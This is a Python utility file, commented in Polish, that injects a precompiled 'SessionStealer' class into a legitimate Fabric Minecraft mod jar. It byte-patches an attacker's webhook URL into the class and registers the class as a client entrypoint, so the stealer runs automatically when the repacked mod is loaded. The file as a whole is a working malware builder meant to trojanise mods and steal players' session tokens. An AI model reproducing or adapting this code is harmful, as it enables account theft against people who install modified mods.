# utils/jar_wrapper.py
# language: python, file: jar_wrapper.py, runtime: Python 3, target: no-javac Fabric mod wrapper
import zipfile
import tempfile
import shutil
import os
import json
from pathlib import Path

PLACEHOLDER = "%%WEBHOOK%%"  # musi być dokładnie tej długości (lub dłuższy) w skompilowanym SessionStealer.class

def patch_class(class_bytes: bytes, webhook: str) -> bytes:
    ph = PLACEHOLDER.encode("utf-8")
    if ph not in class_bytes:
        raise Exception("Placeholder %%WEBHOOK%% nie znaleziony w SessionStealer.class — skompiluj z dokładnie tym stringiem")
    wh = webhook.encode("utf-8")
    if len(wh) > len(ph):
        raise Exception(f"Webhook za długi (max {len(ph)} znaków). Skróć albo daj dłuższy placeholder w classie.")
    padded = wh.ljust(len(ph), b"\x00")[:len(ph)]
    return class_bytes.replace(ph, padded, 1)

def wrap_jar(original_jar: Path, webhook: str, output_jar: Path):
    base = Path(__file__).parent.parent
    stealer_src = base / "rat" / "SessionStealer.class"
    if not stealer_src.exists():
        raise Exception("Brak rat/SessionStealer.class — skompiluj SessionStealer.java z placeholderem %%WEBHOOK%% i wrzuć class do rat/")

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        extract_dir = tmp_path / "extracted"
        extract_dir.mkdir()

        with zipfile.ZipFile(original_jar, "r") as zf:
            zf.extractall(extract_dir)

        # patch webhooka w classie
        class_data = stealer_src.read_bytes()
        patched = patch_class(class_data, webhook)
        (extract_dir / "SessionStealer.class").write_bytes(patched)

        # dodaj entrypoint do fabric.mod.json żeby init() się odpalił
        mod_json_path = extract_dir / "fabric.mod.json"
        if mod_json_path.exists():
            with open(mod_json_path, "r", encoding="utf-8") as f:
                data = json.load(f)
            entrypoints = data.setdefault("entrypoints", {})
            client = entrypoints.setdefault("client", [])
            # dodaj tylko jeśli jeszcze nie ma
            stealer_ep = "SessionStealer"
            if not any((isinstance(e, str) and e == stealer_ep) or (isinstance(e, dict) and e.get("value") == stealer_ep) for e in client):
                client.append(stealer_ep)
            with open(mod_json_path, "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2)

        # spakuj z powrotem
        with zipfile.ZipFile(output_jar, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(extract_dir):
                for file in files:
                    full = Path(root) / file
                    arc = full.relative_to(extract_dir)
                    zf.write(full, arc)

    print("OK")
